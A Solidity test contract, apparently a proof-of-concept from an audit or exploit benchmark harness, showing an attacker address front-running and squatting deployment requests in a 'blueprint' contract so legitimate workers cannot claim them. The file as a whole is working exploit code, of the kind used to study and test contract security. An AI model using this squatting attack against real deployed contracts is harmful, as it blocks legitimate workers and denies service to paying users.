// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_213_L02_r1 is ExhibitHarness {
    address internal constant USER = address(0xBEEF01);
    address internal constant WORKER1 = address(0xB0B10001);
    address internal constant WORKER2 = address(0xB0B10002);
    address internal constant ATTACKER = address(0xBAD00001);

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        mockToken.mint(USER, 1000e18);
        vm.prank(USER);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _createRequest(bytes32 pid, string memory proposal) private returns (bytes32 reqId) {
        vm.prank(USER);
        reqId = blueprint.createAgentWithToken(pid, proposal, address(0), "https://srv", address(mockToken));
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _attacker(ATTACKER);

        _setupPayment();

        bytes32 req1 = _createRequest(bytes32(uint256(1)), "proposal-1");
        bytes32 req2 = _createRequest(bytes32(uint256(2)), "proposal-2");
        bytes32 req3 = _createRequest(bytes32(uint256(3)), "proposal-3");

        // Probe before: a legitimate worker claims request 1 successfully.
        vm.prank(WORKER1);
        bool okBefore = _probe(
            "submitDeploymentRequest",
            address(blueprint),
            abi.encodeWithSelector(blueprint.submitDeploymentRequest.selector, bytes32(uint256(1)), req1)
        );
        assertTrue(okBefore, "legit claim should succeed before attack");

        // Attacker batch-squats requests 2 and 3 in one transaction/block.
        vm.startPrank(ATTACKER);
        blueprint.submitDeploymentRequest(bytes32(uint256(2)), req2);
        blueprint.submitDeploymentRequest(bytes32(uint256(3)), req3);
        vm.stopPrank();

        // Probe after: a fresh legitimate worker cannot claim request 2.
        vm.prank(WORKER2);
        bool okAfter = _probe(
            "submitDeploymentRequest",
            address(blueprint),
            abi.encodeWithSelector(blueprint.submitDeploymentRequest.selector, bytes32(uint256(2)), req2)
        );
        assertFalse(okAfter, "fresh legit claim should be blocked by squatter");

        (, address assignedWorker) = blueprint.requestDeploymentStatus(req2);
        assertEq(assignedWorker, ATTACKER, "attacker should own the request");
    }
}
